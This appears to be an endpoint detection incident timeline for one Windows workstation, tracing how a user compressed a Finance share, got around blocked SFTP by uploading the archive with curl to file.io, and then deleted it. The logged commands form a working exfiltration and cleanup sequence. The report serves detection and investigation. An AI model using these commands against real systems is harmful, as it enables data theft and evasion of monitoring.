# Endpoint Detection & Process Timeline — `NORTHSTAR-W10-FC227`

**Host:** `NORTHSTAR-W10-FC227`  
**User session:** `NORTHSTAR\m.chen`  
**Date:** 2026-11-21 (All timestamps UTC)  
**Telemetry sources:** CrowdStrike Falcon EDR, Windows Security/Sysmon, Host Firewall, USB Device Control  

---

## Chronological Event Timeline

```text
08:47:11Z  PROCESS_START   chrome.exe          PID: 4120   Parent: explorer.exe        CMD: "chrome.exe" --normal session
09:12:04Z  PROCESS_START   7z.exe              PID: 8840   Parent: cmd.exe             CMD: "7z.exe a -p Q3_finance_archive.7z \\fileserver\Finance\Q3_2026\*" (847 MB compressed)
09:14:19Z  PROCESS_START   winscp.exe          PID: 9012   Parent: explorer.exe        NET: TCP SYN 198.51.100.44:22 (SFTP) — FAILED (Blocked by perimeter firewall)
09:15:02Z  NETWORK_CONN    winscp.exe          PID: 9012   NET: TCP SYN 198.51.100.44:22 — FAILED (Blocked by perimeter firewall)
09:17:08Z  PROCESS_START   curl.exe            PID: 9316   Parent: cmd.exe             CMD: "curl.exe -F file=@Q3_finance_archive.7z https://file.io" — HTTP 200 OK
09:17:10Z  NETWORK_FLOW    curl.exe            PID: 9316   DST: 104.21.48.0/20 (file.io CDN)  BYTES_OUT: 888,143,872 (847 MB)  DURATION: 48s
09:19:03Z  PROCESS_START   cmd.exe             PID: 9404   Parent: explorer.exe        CMD: "cmd.exe /c del /f /q Q3_finance_archive.7z" (Archive deleted from disk)
09:21:00Z  DEVICE_AUDIT    usb-monitor         No USB mass storage devices connected during session
14:30:12Z  SESSION_STATE   winlogon.exe        Workstation locked by user (m.chen) — idle
18:02:44Z  SESSION_END     winlogon.exe        User logoff (m.chen)
```

---

## Key EDR Observations

1. **Data Staging (`09:12Z`):** `7z.exe` (non-standard utility located in `C:\Users\m.chen\Downloads\`) compressed 847 MB of files from the Finance share into `Q3_finance_archive.7z` using the `-p` encryption flag.
2. **Channel Fallback (`09:14Z–09:17Z`):** Two consecutive SFTP outbound attempts via `winscp.exe` to external IP `198.51.100.44:22` were blocked by the corporate firewall. Within 2 minutes, the user pivoted to `curl.exe` over HTTPS (`443/tcp`) to `https://file.io`, bypassing the port-22 block.
3. **Anti-Forensics / Cleanup (`09:19Z`):** Two minutes after the 847 MB upload completed, `Q3_finance_archive.7z` was forcefully deleted (`del /f /q`), leaving no local copy for DLP retrospective inspection.
4. **USB Check (`09:21Z`):** No removable USB media was attached; exfiltration occurred exclusively via HTTPS upload.
